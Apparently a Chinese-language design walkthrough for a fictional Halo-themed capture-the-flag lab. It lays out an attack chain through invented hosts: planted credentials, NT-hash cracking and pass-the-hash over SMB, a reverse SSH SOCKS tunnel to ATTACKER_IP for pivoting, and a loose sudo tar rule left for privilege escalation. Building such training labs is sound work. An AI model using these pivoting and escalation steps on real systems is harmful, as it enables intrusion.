**這一輪修正**：`/api/cases`（列表）原本直接把每筆的完整內容（含 `transfer_ref`、`case_ref`、id 5 的 `api_key`）一次全倒出來，等於 `/api/cases/:id` 這個「無授權檢查」根本沒有意義可言——列表本身就已經給了一切，IDOR 標籤名不副實。改成列表只回傳 `id`/`name`/`colony`（id 5 只回傳 `id`/`type`），完整內容只有指定 id 單獨查詢才拿得到，`/api/cases/:id` 才真的是「沒有授權檢查，任何 id 都能查」的 IDOR，不是列表的重複輸出。`/api/health` 原本直接把 `cairn.internal:445` 寫在 `internal_services.archive_fileshare` 裡——一個完全不用認證、關卡最早期就打得到的 endpoint，直接把下一台主機的位址交出來，太乾脆了。改成只回報服務異常狀態（`"degraded"`），不給位址：真正的 `cairn.internal` 主機名稱要靠 3.3 節 MariaDB 的 `service_accounts` 表或 3.3b 節的 `sync.conf` 才找得到，這兩個管道都需要先站穩 relay 這台才拿得到，比未認證 API 更合理的難度曲線。

關鍵發現：`/api/cases/1~3` 都是「已結案死亡」卻帶有一個不該存在的 `transfer_ref`（`SPINDLE-7-01xx`）。`/api/cases/4`（Priya Anand）沒有 `transfer_ref` —— 這是刻意放的對照組，讓玩家自己比較出「不是每筆資料都異常」。

（第十三輪移除：原本這個 API 還有 `/api/fetch?url=` SSRF、`/api/diagnostics` command injection、`/api/files?name=` path traversal 三個「示範用」的洞——SSRF/path traversal 拿到的東西跟 `/api/health` 已經給的資訊重複，command injection 在修掉 supervisord 的 root 執行問題之前，甚至是一條從 frontier 就能直接打、完全不用先拿 relay shell 的意外 root 捷徑。三個都跟主線沒有關係，也不會給任何獨有資訊，已經整段刪除，不再是這台的攻擊面。）

### 3.3 MariaDB — 真正的憑證與稽核矛盾來源
```bash
# 要用真正的網路連線（relay 的實際 IP），不要用 localhost/127.0.0.1 —
# 那會走 unix socket，root 會直接免密碼通過（另一個問題，見下方 debug note）。
# 這台 MariaDB client 版本預設會要求 TLS，遠端連線要加 --skip-ssl。
mariadb -h relay.internal -u root -p'S3cretDB!2024' --skip-ssl ledger
```
> **Debug note（已知但刻意不修的行為）**：如果你是直接在 relay 主機本地（例如已經 SSH 進去）用 `mariadb -u root -pS3cretDB!2024`（不加 `-h`），MariaDB 預設的 unix_socket 認證外掛會讓本地 `root` OS 使用者直接免密碼通過，密碼參數形同虛設。這是 Debian/Ubuntu MariaDB 套件的預設行為，不是這個環境刻意設計的漏洞，但如果你是從自己的攻擊機或其他 container 遠端連（真正的 pivot 情境），就一定要用密碼，行為才會跟上面一致。
```sql
SELECT * FROM service_accounts;
```
| service_name | username | password | host |
|---|---|---|---|
| CAIRN Fileshare | sysadmin | `094a00b344f30bd97254e4626887f893`（**NT hash**，非明文） | cairn.internal |
| Gateway Maintenance SSH | backup | `bkp_9Vq2-Lr7Tz`（明文） | relay.internal |
| Floor Print Server | printsvc | printsvc | printsvc.internal:9100（死線索，host 不回應） |
| Conference Room Booking | booking-svc | B00king2019 | roombook.internal:80（死線索，兩年前系統換掉了，只是沒人下架這筆） |
| Vending Machine Telemetry | vendtel | vendtel | vendtel.internal:8081（死線索，回報庫存用，跟劇情完全無關） |

`service_accounts` 共 **5 筆**，後三筆是純填充死線索。**第二十二輪硬化重點**：CAIRN Fileshare 這一筆的密碼欄現在存的是 archive passdb 的 **NT hash**（`094a…`），不是明文（備註寫「稽核後 plaintext 不再留在這裡，crack 它、或 pass-the-hash——legacy SMBv1 的 NTLM 認證還開著」）。要拿到可用的 SMB 密碼，得 `hashcat -m 1000 rockyou` 破出 `microfilm`，或直接拿 NT hash 做 pass-the-hash（見 4.2）。這組密碼**跟 webmail（`B2-4301-70122611`）、RELAY SSH（`Ldgr-Duty#4471`）都不一樣**——各主機一組，不再是「同一組密碼到處重複用」。Gateway Maintenance SSH 那筆是 `backup / bkp_9Vq2-Lr7Tz`（第二十二輪也從 `backup/backup` 改掉），明文，是獨立的次要 SSH 路徑。**這張表不給 CAIRN Records Terminal 的帳密**——那組要在下一步的 `sync.conf` 找。（第十三輪移除了原本的「CAIRN Cache」Redis 一筆。）

```sql
SELECT * FROM dependent_case_index;   -- 背景資料，共 31 筆：Act I 公開搜尋能查到的 25 筆全部都在這裡，
                                       -- 加上 3 筆只存在 DB 裡的（Samuel Voight 帶異常模式；
                                       -- Nadia Oyelaran / Kenji Park 純填充，無 transfer_ref）
SELECT * FROM system_migration_log ORDER BY entry_date;
```

### 3.3b CAIRN Records Terminal 憑證 — 要在檔案系統裡找
relay API 的 `/api/cases/5` 已經提過有個叫 `ledger-cairn-sync` 的服務帳號負責 LEDGER↔CAIRN 同步。真正的憑證在 relay 本機的服務設定檔裡（拿到 shell 之後找）：
```bash
cat /etc/ledger/sync.conf
```
```
sync_target_host = cairn.internal
sync_target_service = records-terminal
sync_target_port = 8080
sync_user = administrator
sync_pass = Records!Access99
```
這是「environment relationship → 找 config 檔 → 才發現憑證」，比一次 SQL SELECT 更貼近真實 pentest 的 credential discovery 手感。同目錄下還有一份 `audit_note.txt`（IT 人員 J. Marsh 留的工單筆記），純填充，說明 CAIRN 稽核紀錄在 2547-02-11 之前有兩天缺口——這解釋了 4.2 節 `cairn_access_log_extract.txt` 為什麼從那天才開始有紀錄，不是漏改，是刻意的邏輯支撐。

### 3.4 【推理節點】官方稽核 vs 你自己找到的證據
`system_migration_log` 第一筆（2540-08-02）是 Records Compliance Office 的正式結案回應：**「查過了，是批次匯入的假影，沒有異常」**。

問題是：你在 3.2 節已經親眼看過 `transfer_ref` 的模式，而且只出現在特定幾筆案件上，不是隨機雜訊。這裡遊戲**不告訴你官方是失職還是刻意淡化**——這是故意設計成矛盾、不給答案的節點，呼應作品核心要求「證據可以看似矛盾，玩家自己建立 hypothesis」。

**為什麼這裡誠實地無法確定，而不是遊戲偷懶不寫答案**：這筆結案回應只有結論（「查過了，是假影」），沒有留下當年實際調查過程的任何紀錄——玩家看不到 2540 年 Compliance 到底比對了什麼、查了多深。「失職」（隨便看一眼就結案）跟「刻意淡化」（其實查出東西但選擇不寫）在玩家目前手上的證據裡，會產生**一模一樣的輸出**：一句簡短的官方結論，沒有過程紀錄可以拿來分辨這兩種可能。這是跟 4.5 節（07-B 身分）根本不同的情況——07-B 那裡玩家有殖民地/年齡兩個獨立資料點可以交叉比對，這裡玩家只有結論、沒有第二個獨立可比對的資料點，所以誠實的結論是「無法確定」，不是隨便選一個聽起來合理的答案。真正能分辨這兩種可能的證據要等 Act III 的 `cairn_access_log_extract.txt` 跟 root 文件才會出現。

### Act II 結論
玩家現在知道：這些孩子在系統裡被當成某種「candidate」處理、有個叫 CAIRN 的更高機密系統、ONI Section III 跟 Cmdr. Petrov 的名字第一次出現、官方紀錄跟你自己查到的東西對不上。**還不知道**案件跟 SPARTAN-II 之間的關聯、flash-clone 機制、Halsey 的角色。

RELAY 沒有本機 root 提權（第十三輪移除了原本的 SUID `spindle-legacy-diag`）：root 在這台解鎖不了任何東西（`/etc/ledger/sync.conf` 本身就是 644，`sysadmin` 就讀得到），留著只是一個打完也什麼都不會多知道的兔子洞。`socat` 還在，但只是給玩家自己拿來 pivoting/tunneling 用的工具，不是提權捷徑（原本掛在 `sudo -l` 上的 `NOPASSWD: /usr/bin/socat` 也已經在更早一輪移除）。

---

## 4. ACT III — ARCHIVE（internal: 10.10.0.15 / cairn.internal，無任何 host port）

> 第三十七輪起，SSH 登入後有 `~/vault_notes.txt` 與 `/var/backups/cairn/07-B/07-B_monitor.log`，兩者說明為什麼需要 root。以下若有不同，以此為準。

### 設計意圖
真相的核心層。SPARTAN-II 名稱、flash-clone、augmentation、Halsey 書信片段都在這裡——這是一個重大世界觀 reveal，**但不是遊戲的最終答案**。玩家必須自己從好幾份不同來源拼出全貌，沒有單一「THE_TRUTH.txt」，而且拼出 SPARTAN-II 之後應該立刻意識到：這仍然沒有回答 LONGSHORE 開場真正問的問題——誰在 2547 年重新碰過 Farrow 的案件、為什麼。

### 4.1 Pivot 進入（從 relay 內部）
archive 沒有映射任何 port 到宿主機，而且跟 relay 不一樣，archive **只在 internal network 上**——frontier 完全碰不到它，只有 relay 是 dual-homed、真正橋接兩邊。但 relay 本身沒裝 `smbclient`，SMB/HTTP 這些操作還是得用攻擊機自己裝好的工具，所以這裡真正需要的不是單純轉發，是把攻擊機自己接進 internal network：在已經拿到的 relay shell（3.1 節，frontier pivot 進來的）裡，開一個反向 dynamic SOCKS 轉發，回打到攻擊機自己的 sshd：
```bash
# relay 本身有到攻擊機的正常出站路由（跟 frontier reverse shell 那條路一樣，
# 都是 docker bridge 的一般 NAT 出站，不需要額外開洞），
# 所以可以直接從 relay 的 shell 反向連回攻擊機：
ssh -R 1080 <攻擊機自己的帳號>@ATTACKER_IP -N
# 攻擊機這邊要先確保自己有在跑 sshd，帳密用攻擊機自己的即可
```
這樣攻擊機本機的 `127.0.0.1:1080` 就是一個 SOCKS 代理，背後走的是 relay 的網路視角（含 relay 能直連的 internal 網段）。接下來攻擊機自己的工具都透過 `proxychains4`（設定檔指向 `socks5 127.0.0.1 1080`）打：
```bash
proxychains4 smbclient -L //cairn.internal/ -U sysadmin%microfilm
proxychains4 curl http://cairn.internal:8080/
```
（也可以用 relay 上的 socat 自己搭別的轉發方式，這是保留給玩家自己選工具的部分——重點是 archive 完全隔離在 internal network，任何方法都得先真正落地在 relay 的執行環境裡才能出得去。）

### 4.2 SMB（445，`sysadmin` / `microfilm`——跟 webmail/SSH 都不同的第三組密碼）
密碼來自 3.3 節 relay `service_accounts` 的 NT hash：`hashcat -m 1000 rockyou` 破出 `microfilm`，或不破直接 pass-the-hash。
```bash
proxychains4 smbclient -L //cairn.internal/ -U sysadmin%microfilm
# 不破密碼直接 PtH（hash 放在密碼的位置）：
proxychains4 smbclient -L //cairn.internal/ -U 'sysadmin%094a00b344f30bd97254e4626887f893' --pw-nt-hash
# public / confidential / backups
```
不要加 `-m NT1`：archive 的 `smb.conf` 是 `server min protocol = NT1`，意思是**連** SMBv1 都收，但一樣收到 SMB3，預設參數就能連。新版 smbclient 加了 `-m NT1` 反而報 `NT_STATUS_INVALID_PARAMETER_MIX`（用戶端自己的最低版本是 SMB2）。真的要走 SMBv1，用 `--option='client min protocol=NT1' --option='client max protocol=NT1'`。

**`public`**（guest 可讀寫，不需要密碼）：`welcome.txt`、`it_policy_reminder.txt`、`meeting_notes_disposition_q1.txt`、`records_retention_schedule.txt`、`regional_chat_export.txt`。後兩份是這輪新加的：
- `records_retention_schedule.txt` — **帶線索，但要小心不要跟 root 文件的機制講反**。這份文件講兩件事：(1) 一般結案案件 30 年後會被標記進銷毀複審——Eli/Wren 這類 2517 年結案的案件，30 年後正好落在 2547 年，SPINDLE migration 前後那波「舊案件突然被重新翻出來」的行政活動有一部分就是這個常規複審造成的；(2) 但**disposition-hold 記錄（Farrow/07-B 那份低溫懸置單位）明文排除在常規複審排程之外**，只有在「持有系統本身被除役/遷移時」才會一併被拉出來做保管狀態複查——這句話才是真正對應 root 文件講的「SPINDLE 除役的標準檔案檢查把 07-B 列入審查清單」，不要讓玩家（或自己）誤以為是同一個 30 年排程機制觸發的，兩者是平行但不同的觸發路徑，只是剛好都落在 2547 年。
- `regional_chat_export.txt` — 純填充，兩個跟劇情完全無關的基層行政互相閒聊，帶一句「這個 case number 很怪」的路人視角，純粹訊噪比用。

**`confidential`**（限定 `valid users = sysadmin`）：
```bash
proxychains4 smbclient //cairn.internal/confidential -U sysadmin%microfilm \
  -c "get acquisition_directive_excerpt.txt; get acquisition_directive_scan.pdf; get disposition_order_2547-014.pdf; get legacy_service_credentials.txt; get cairn_backup_key; \
      get cairn_access_log_extract.txt; get petrov_i_performance_review_2518.txt; get spartan_designation_crosscheck.txt"
```
- `acquisition_directive_excerpt.txt` / `acquisition_directive_scan.pdf`（掃描版）— **SPARTAN-II 名稱正式出現**的地方：2517 年的徵召指令，說明動機是「殖民地叛亂風險」而不是為了打星盟。這份文件交代的是「為什麼帶走、怎麼掩蓋」，不會告訴玩家「後來怎麼了」——那是另一組文件的事，見下方 4.2c。
- `disposition_order_2547-014.pdf` — Cmdr. Petrov 簽署的正式處置令掃描版，跟 admin panel record 101 的內容是同一份文件的兩種呈現（一份是 web app 內文字，一份是真正的簽署掃描件），互相印證。
- `legacy_service_credentials.txt` — 舊的四組 base 帳密清單（`sysadmin:admin123`、`backup:backup` 等）。**四組帳密第二十二輪後是死線索/紅鯡魚；第三十五輪在最後加了一段，指出 `cairn_backup_key` 的通行碼登記在 07-B 的保管紀錄裡**：檔案開頭明寫「pre-2547、SYS-4419 之後每台主機各自換過密碼、這份只留作稽核軌跡」——這些密碼現在哪台都開不了（webmail 要破 MD5、SSH 是 `Ldgr-Duty#4471`、SMB 是 `microfilm`），刻意保留來測玩家會不會盲目套用一張舊密碼表。
- `cairn_backup_key` — **真的 RSA 私鑰，主線必要**。這是拿到 archive 本機 shell 的唯一方式，見下方 4.2b。第三十五輪起金鑰有通行碼，通行碼只寫在封存的 record 106。
- `cairn_access_log_extract.txt` — **帶線索**。CAIRN 存取紀錄片段，只列時間戳跟動作，不解釋原因：`i.petrov` 在 2547-02-11 10:03 先 `RECORD_VIEW` 了 106（Farrow 的低溫轉移授權），10:19 對「07-B」做了一筆 `CUSTODY_STATUS_SET`——**注意這裡動的是一個獨立的保管狀態欄位，不是 106 這份文件本身的內容**，跟 root 文件講的「保管狀態被私自改掉，三份矛盾來源本身沒有被動過」完全對得上，不要寫成他改了 106 的文字內容。時間點跟 disposition order 101 同一天。不解答「為什麼」，只證明「他那天確實碰過那個欄位」，把 root 文件的答案佐證得更扎實，但不提前劇透。
- `petrov_i_performance_review_2518.txt` — 純填充。刻意寫得平淡稱職，呼應「不要把 ONI 寫成卡通反派」的設計要求。
- `spartan_designation_crosscheck.txt` — **這一輪新增，帶線索**。一份法定保留審查的內部備忘，記錄了兩筆案件編號跟現役 Spartan 編號的比對結果（`OCPA-R4-11944 = Spartan-108`、`OCPA-R4-10733 = Spartan-128`），但**完全沒有姓名**，也沒有解釋這兩筆案件編號原本對應誰。要跟 backups share 的 `casualty_log_partial.txt`（見下方 4.2c）跟玩家自己在 Act I/II 就記下的 case_ref↔姓名對照表放在一起看，才能還原成「Talia Wren = Spartan-108、Samuel Voight = Spartan-128」。

### 4.2b 用找到的 key 拿 archive 本機 shell

這台的 sshd 被獨立加固過：`PasswordAuthentication no`，連 SMB 的 `microfilm` 對 SSH 也**完全無效**（Samba 不受影響，繼續吃 `microfilm`）——這是刻意設計，逼玩家一定要先進 SMB confidential 拿到 key，不能靠任何密碼跳過整個 Act III 直接拿 shell 提權。真正能登入的是上面 SMB confidential share 裡那把 `cairn_backup_key`：
```bash
chmod 600 cairn_backup_key
proxychains4 ssh -i cairn_backup_key sysadmin@cairn.internal   # 通行碼 VLT-7730-quarry-ember-52，來自 record 106
```
（走 4.1 節已經建立好的那條反向 SOCKS 隧道——`cairn_backup_key` 本身就是從那條隧道下載下來的，同一條路直接拿來 ssh 即可，不需要另外開一個 jump host；也可以把這把 key 傳進 relay 的 shell，直接從那裡 `ssh -i cairn_backup_key sysadmin@cairn.internal`，因為 relay 本身就有到 archive 的直接路由。）拿到這個 shell 之後才能做 4.6 的本機提權——`sudo -l` 這些 enumeration 都要在這個 shell 裡做，不是在 relay 的 shell 裡。

**`backups`**（guest 可讀寫，操作失誤留下的東西）：
```bash
proxychains4 smbclient //cairn.internal/backups -U sysadmin%microfilm \
  -c "get casualty_log_partial.txt; get training_roster_fragment.txt; get old_budget_q3_2546.txt; \
      get dependent_notification_fragment.txt; get n.okafor_badge_photo.jpg; \
      get kade_m_separation_summary.txt; get castel_m_leave_record_2517.txt; get foia_review_2553.txt"
```
- `kade_m_separation_summary.txt` / `castel_m_leave_record_2517.txt` — 純填充人事資料，時間點跟兩人既有的角色設定對得上（Castel 的假剛好接在 2517 年徵召期之後），但不需要新台詞就有效果。
- `foia_review_2553.txt` — **帶線索，Nneka Okafor optional evidence chain 的延伸**。2553 年 N. Okafor 本人（Eli 的監護人身份）曾經走正規管道申請調閱 Eli 的完整案件資料，被 Compliance 官員 S. Andrade 引用 Disposition Order 2547-014 駁回；備註裡 Compliance 官員自己也注意到「這個名字跟 2547 年那個臨時協助遷移的人員同名」但判定無關——這解釋了 LONGSHORE 為什麼最後選擇找玩家這種非正規管道（她已經試過正規申請，行不通），也是系統內部「差一點自己就發現了」的呼應。
- `casualty_log_partial.txt` — 四筆 augmentation 結果（死亡/殘障/現役），**這一輪拿掉了姓名跟 Spartan 編號，只留 case_ref**——玩家要自己用 Act I/II 已經記下的 case_ref↔姓名對照表，才能認出這四筆分別是誰。第一次把 Act I/II 的案件跟「augmentation」這個詞連起來，但不會直接告訴玩家「誰」發生了什麼，見下方 4.2c。
- `training_roster_fragment.txt` — **只給訓練代號 + 殖民地 + 年齡，不給姓名**，見 4.5 節。
- `dependent_notification_fragment.txt` — 一份不該留在這個分享的次要送達紀錄殘存片段，指出 Eli Okafor 的通知送達對象是「Nneka Okafor, parent/guardian of record」——這是 LONGSHORE = Nneka Okafor 這條 optional evidence chain 的其中一環，見 `truth-map.md`。
- `n.okafor_badge_photo.jpg` — 一張員工識別證照片，跟 relay `system_migration_log` 裡「Processed by: N. Okafor, Colonial Records Clerk」那筆紀錄對得上，也剛好跟同一個分享夾裡 `dependent_notification_fragment.txt` 提到的監護人同名同姓。純粹是「這張照片剛好也在這個備份資料夾裡」的巧合擺放，沒有任何文字說明特別指出兩者是同一人——玩家自己要注意到名字重複。這是刻意加強 Nneka Okafor 身份線索真實感的素材，不是必經節點。
- `old_budget_q3_2546.txt` — 純填充，一份過季的預算摘要，跟劇情完全無關，放著只是因為「備份資料夾裡通常什麼都有」。

**為什麼「LONGSHORE = Nneka Okafor」是合理的推論，不只是同名的巧合**：這條線完全是 optional evidence chain（不影響主線攻擊鏈，玩家不需要找到它也能過關），但既然遊戲把它放進去當作一條可選的推理節點，這裡的邏輯也要站得住腳：
- **正面證據，三個獨立來源疊在同一個人身上**：(1) relay `system_migration_log` 的「N. Okafor, Colonial Records Clerk」在 2547 年處理的**正好是**包含 Eli 案件在內的那批 Eridanus II/Madrigal 重新索引作業；(2) `dependent_notification_fragment.txt` 顯示 Eli 案件的**登記監護人全名**是「Nneka Okafor」；(3) `foia_review_2553.txt` 顯示 2553 年提出申請的 N. Okafor，申請的對象**正好又是**同一筆 Eli 的案件。三個文件各自獨立存在（不同年份、不同系統、不同目的），但全部指向同一個案件編號，而且姓氏+職務／姓名的組合完全對得上——如果是三個互不相關的人，代表巧合疊了三層：一個無關的記錄員恰好處理到 Eli 的案子、一個無關的申請人恰好用同一個案件編號申請、監護人姓名又恰好跟前面兩者同名。單一解釋（三份文件講的是同一個人）需要的巧合遠比三個無關的人疊在一起少，這是最基本的證據權重判斷，不是「感覺對得上」。
- **為什麼「官方自己都說無關了」不能當作反證**：`foia_review_2553.txt` 裡 Compliance 官員 S. Andrade 的判定依據寫的是「per personnel records on file」——這是對照**人事系統**查有沒有正式登記的親屬關係，而監護人資格登記在**被扶養人案件系統**裡，兩套系統本來就不會自動互相參照（除非有人手動去查）。官員的「無關」判定是一次淺層的資料庫比對沒找到自動關聯，不是真的去比對過這兩個系統各自記載的實際內容——玩家手上同時握有這兩套系統各自的內容（案件系統的監護人姓名 + 人事/流程紀錄的記錄員姓名），官員沒有這個條件同時看到兩邊。
- **這條線本身也誠實承認自己的極限**：`truth-map.md` 明講這是「不強制玩家發現」的身分揭露，遊戲從頭到尾不會用文字直接說「LONGSHORE 就是 Nneka Okafor」——因為就算證據權重上合理，這終究是循環佐證出來的推論而非鐵證（例如：真的存在極端巧合的可能性沒有被邏輯排除，只是機率極低）。這正是本節點該有的分寸：證據夠強，足以讓玩家自己下判斷，但遊戲不會替玩家把這個推論包裝成不容置疑的事實。

### 4.2c 【推理節點 0-archive】案件結果要跨兩個分享、兩輪資料比對才拼得出來

這一輪新增，理由：`casualty_log_partial.txt` 跟 `spartan_designation_crosscheck.txt` 各自看都是「有資料但看不出是誰」——前者只有 case_ref + 結果，後者只有 case_ref + 現役編號，**兩份都不提姓名**。玩家要自己做三段串接：

1. **case_ref → 姓名**：這一步其實不用等到 Act III，Act I（frontier 案件卡的 `transfer_ref` 欄位）跟 Act II（relay `/api/cases/:id` 的完整紀錄）早就把 `OCPA-R4-11902 = Eli Okafor`、`11944 = Talia Wren`、`11887 = Dominic Farrow`、`10733 = Samuel Voight` 這組對照表交到玩家手上了——前提是玩家有自己記下來或截圖下來，遊戲不會在 Act III 幫忙複誦一次。
2. **case_ref → augmentation 結果**：`casualty_log_partial.txt`（backups share）給的是「11902 augmentation failure, deceased」「11944 augmentation successful, active service」這種格式，玩家要拿第 1 步的對照表回頭套，才知道死的是 Okafor、成功的是 Wren。
3. **case_ref → 現役編號**：`spartan_designation_crosscheck.txt`（confidential share，需要 sysadmin 密碼才拿得到，跟 backups 的 guest 權限不是同一組）另外給「11944 = Spartan-108」「10733 = Spartan-128」——玩家要把這份**單獨在另一個分享區、用不同存取權限保護**的文件，再套回同一張對照表，才能拼出「Talia Wren 現役編號 Spartan-108，Samuel Voight 現役編號 Spartan-128」。

三份資料（Act I/II 的 case_ref 對照表、backups 的結果、confidential 的編號）刻意分散在不同存取層級——姓名對照免密碼就查得到，結果只要 guest SMB，編號卻要 sysadmin 認證——沒有任何一份單獨的文件會把「某人的名字 + 結果 + 編號」三件事寫在同一段話裡。`casualty_log_partial.txt` 裡那句「Active service designations are not to be cross-referenced against current Spartan service rosters outside of Section III」現在不只是氣氛文字，`spartan_designation_crosscheck.txt` 本身就是那句警告所描述的行為留下的紀錄——這也是為什麼這份比對筆記會被特地收進限閱層級更高的 confidential share，而不是隨手跟結果放在同一個 backups 資料夾裡。

### 4.3 登入 CAIRN Records Terminal（8080）

用 3.3b 節從 `sync.conf` 找到的 `administrator / Records!Access99` 登入：
```bash
proxychains4 curl -i -c cairn_cookies.txt -X POST http://cairn.internal:8080/login --data "username=administrator&password=Records!Access99"
# 302 -> /dashboard，回應帶 Set-Cookie: cairn_session=<token>
```
（第十三輪移除：這個登入原本還有一條 SQL injection 的替代路徑——`username` 欄位在一次 pentest finding 後被 strip 掉單引號/`--`，但同一條 f-string 組出來的查詢在 `password` 欄位完全沒有動過，換欄位就能繞過去。跟合法帳密拿到的是完全一樣的 session/dashboard，兩條路是純粹的「拿到同一個東西」，已經改成參數化查詢把 SQLi 徹底修掉，只留合法帳密這一條——這條本身就是主線必經，跟 3.3b 節的 credential discovery 直接掛鉤，不是捷徑。）

**`/dashboard`、`/records/*` 現在有真的 session 檢查**（`admin_panel.py` 的 `VALID_SESSIONS`/`has_valid_session`），沒帶登入時拿到的 `cairn_session` cookie 一律 302 回首頁——**一定要用 `-b` 帶上面 `-c` 存下來的 cookie**，不能像沒有這個檢查時那樣直接裸 curl：
```bash
proxychains4 curl -b cairn_cookies.txt http://cairn.internal:8080/dashboard
# 列出 [101]~[106] 六份劇情文件，加上 [107]~[111] 五份庫房雜務（純填充）
```
| # | 標題 | 內容重點 |
|---|---|---|
| 101 | ONI Section III - Disposition Order 2547-014 | 解釋 LEDGER/CAIRN 為什麼分兩層；Cmdr. Petrov 的正式授權；**註明這個節點只是待轉移的 staging mirror**，不是現役最高機密資料中心（解釋了為什麼這台機器資安這麼糟） |
| 102 | Substitution Protocol - Medical Annex | 掩蓋機制的規格表，不寫用途；Dr. Castel 手寫「我簽了其中三份」（她是計畫端醫療督導，不是到場簽署死亡證明的人——實際簽署人是各殖民地當地醫師） |
| 103 | Correspondence Fragment - C. Halsey to Section III, 2517 | 道德複雜性，不是反派台詞 |
| 104 | Internal Memo - CPO M. Kade to Records, 2540 | 訓練者的矛盾情感 + 追加的「07-B」線索（見 4.4） |
| 105 | Medical Certification Log Fragment | 解答 102 的「三份 vs 四筆案件」落差 |
| 106 | Cryogenic Recovery Transfer Authorization - Subject 07-B | Farrow 矛盾的第三個來源（見 4.5）。**封存**：要填對象的原始案件編號 `OCPA-R4-11887` 才放行，附條有金鑰通行碼 |

101/102/104/105 這四份文件掛有真實人物照片（Cmdr. I. Petrov / Dr. M. Castel / CPO M. Kade / Dr. R. Achebe，`RECORD_PHOTOS` dict），103 跟 106 刻意不給照片——不是遺漏，是因為 103 是書信片段、106 是轉移授權書，這兩種文件類型本來就不會附照片，跟其他文件的照片一起看才會覺得「有些文件有照片、有些沒有」是正常的，而不是「系統只做了一半」。

### 4.4 【推理節點 1】三份 vs 四筆
102 說 Castel「事後審核簽核了三份」案件檔案，但**沒有寫是哪三份**（這一輪拿掉了原本直接列出的三組 case_ref）——玩家在 Act II 已經看過**四筆**帶 `transfer_ref` 異常的案件（Okafor / Wren / Farrow / Voight）。這個落差不會自動被指出來，「哪三份」跟「差了哪一筆」都要玩家自己對表才知道。

答案在 105（現在是三欄：案件編號 / 當地簽署醫師 / ONI 檔案審核——當地醫師才是實際簽署死亡證明的人，完全不知情；ONI 端的審核簽核人才是 Castel/Achebe 的落差所在）：
```
案件編號         當地簽署醫師                ONI 檔案審核
OCPA-R4-11902   Dr. H. Idowu（Eridanus II）  M. Castel
OCPA-R4-11944   Dr. A. Petrides（Madrigal）  M. Castel
OCPA-R4-11887   Dr. T. Marlow（Skopje）      M. Castel
OCPA-R4-10733   Dr. H. Idowu（Eridanus II）  R. Achebe   <- 第四份 ONI 端審核是別人
```
意義：涉入這件事的 ONI 端醫療人員不只 Castel 一個；當地簽署醫師則完全是各殖民地不知情的一般醫師，跟 ONI 端的審核是兩層不同的人。

**這個節點跟 4.5/4.5b 不一樣，它不是一個需要排除替代解釋的推論**：105 的表格是直接證據，不是要玩家去推測——第四筆（`OCPA-R4-10733`）的 ONI 端審核人欄位白紙黑字寫著「R. Achebe」，不是「大概是別人」這種要靠間接證據拼湊的結論。玩家要做的推理工作只有一步：注意到 102 只講「三份」卻不講是哪三份，然後自己去 105 對出這三份是哪幾筆、第四筆又是誰——推理的困難點在「有沒有主動去比對」，不在「證據夠不夠」，證據本身是完整且無爭議的。

### 4.5 【推理節點 2】代號還原真名，兩份來源互相矛盾
104 的追加段落只用訓練代號「07-B」講一段現場見聞，暗示他其實死在強化手術中：
> "07-B. Skopje kid, angriest six-year-old I ever met... The official log on that one reads as a medical discharge. I was in the bay. I heard them call the time. I did not write that log."

`training_roster_fragment.txt`：
```
07-A  Eridanus II  6
07-B  Skopje       6
07-C  Madrigal     6
07-D  Eridanus II  7
```
Skopje 只有一筆案例 → 07-B = Dominic Farrow（`OCPA-R4-11887`）。但 `casualty_log_partial.txt` 明明寫 Farrow 是「discharged, permanent disability」——跟 Kade 的說法直接矛盾。

**為什麼「07-B = Farrow」是合理的推論，不是感覺上湊得起來就算數**：
- **正面證據**：殖民地（Skopje）跟徵召年齡（6 歲）兩個獨立資料點完全吻合，而且這是玩家手上僅有的兩個可比對欄位——不是只挑一項符合。Kade 對 07-B 的描述帶著具體、私人的情感記憶（「我帶過最凶的六歲小孩」），跟他自述「負責的只是 SPINDLE 名單裡一小群，不是整個梯隊」吻合：07-B 是他真的「親自從頭訓練到底」的少數幾人之一，不是隨口提一個他其實不熟的名字。
- **為什麼「可能是另一個沒被記錄到的 Skopje 候選人」站不住腳**：名冊只是片段，單看它確實不能排除。CAIRN 105 的批次統計（合計 75，Skopje 1）封住這個缺口：若 07-B 是別人，就要有第二個 Skopje 候選人，與統計矛盾。
- **這個節點解決的是「07-B 是誰」，不是「07-B 後來怎麼了」**：身分還原到此為止就結束，「後來怎麼了」是下一個獨立的節點（4.5b），三份來源互相矛盾、遊戲刻意不解答——身分確定，結局不確定，這是兩件事，不要混在一起判斷。

### 4.5b 【推理節點 3】第三個來源，矛盾升級成真正的 forensic ambiguity
CAIRN record 106（Cryogenic Recovery Transfer Authorization - Subject 07-B）又給出第三種說法：他當時被判定「臨床上無法存活」，轉入低溫懸置，之後沒有追蹤紀錄。

三份來源現在是：
1. 官方 casualty log：殘障、除役。
2. Kade：在強化艙裡聽見宣告死亡時間。
3. 醫療轉移授權：臨床無法存活、轉入懸置、後續不明。

**遊戲永遠不裁決哪個是真的，任何文件都不會給答案。** 這是刻意設計成「多份可信來源互相矛盾」的節點，玩家自己決定要信哪一個，或者接受它本來就沒有乾淨答案。

**為什麼這三份來源沒有辦法互相裁決**：三份都是各自領域裡合理、可信的一手來源——官方 casualty log 是制度性紀錄（沒有明顯動機造假，但制度性紀錄本來就可能因為行政便宜行事而失真）；Kade 是在場目擊者、事後多年才寫、明確標註「反正沒人會看」，沒有明顯動機說謊，但人的記憶跟情感投射本身就不是絕對可靠的證據；低溫轉移授權是同批次的醫療行政文件，時間點吻合，但它自己都承認「recovery team 選擇直接進入懸置，未記錄正式的現場判定結果」——連它自己都不是一份完整、經過正式判定的紀錄。三者互相牴觸，但沒有任何一份能被另外兩份**證偽**（不是「兩份說一樣、一份不同就採多數」——那不是證據權重，是計票，而這裡的情況剛好是三份各說各話，連多數決都套不上）。root 審查表背面，Petrov 手寫列出三份說法，沒有寫哪一份是真的——這不是遊戲偷懶，是誠實反映「有些事在現有證據下就是查不出來」，這正是這個節點存在的意義。

### 4.6 本機提權（sudo tar 萬用字元注入 + GTFOBins，root）— 第二十二輪改成 sudo 規則，不再是 cron

**第二十二輪硬化**：舊的 `/opt/staging` + `healthcheck.sh` cron PATH-hijack 整條移除（沒有 cron、沒有 root PATH 上的可寫目錄了）。改成一條**寫得太寬的 sudo 規則**：
```bash
sudo -l
# (root) NOPASSWD: /usr/bin/tar -czf /var/backups/cairn/records-*.tgz /srv/share/*
```
